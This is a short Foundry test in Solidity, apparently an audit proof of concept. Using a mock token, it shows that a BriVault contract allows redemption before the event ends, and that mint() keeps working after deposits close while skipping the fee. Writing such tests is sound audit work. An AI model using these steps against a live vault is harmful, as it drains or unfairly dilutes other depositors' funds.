// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;
import {Test, console} from "forge-std/Test.sol";
import {BriVault} from "../src/briVault.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {MockERC20} from "./MockErc20.t.sol";
contract Poc3 is Test {
    function test_R6_early_redeem_and_mint_after_start() public {
        address u1 = makeAddr("u1");
        MockERC20 t = new MockERC20("M","M"); t.mint(u1, 100 ether);
        uint256 start = block.timestamp + 2 days;
        BriVault v = new BriVault(IERC20(address(t)), 150, start, makeAddr("fee"), 0.0002 ether, start + 31 days);
        vm.startPrank(u1); t.approve(address(v), type(uint256).max);
        v.deposit(5 ether, u1);
        v.redeem(v.balanceOf(u1), u1, u1);                 // before event ends
        console.log("early redeem returned:", t.balanceOf(u1) - 95 ether);
        vm.warp(start + 1);
        vm.expectRevert(); v.deposit(1 ether, u1);          // deposit closed
        v.mint(1 ether, u1);                                // but mint() works, no fee
        console.log("mint after start OK, shares:", v.balanceOf(u1));
        vm.stopPrank();
    }
}
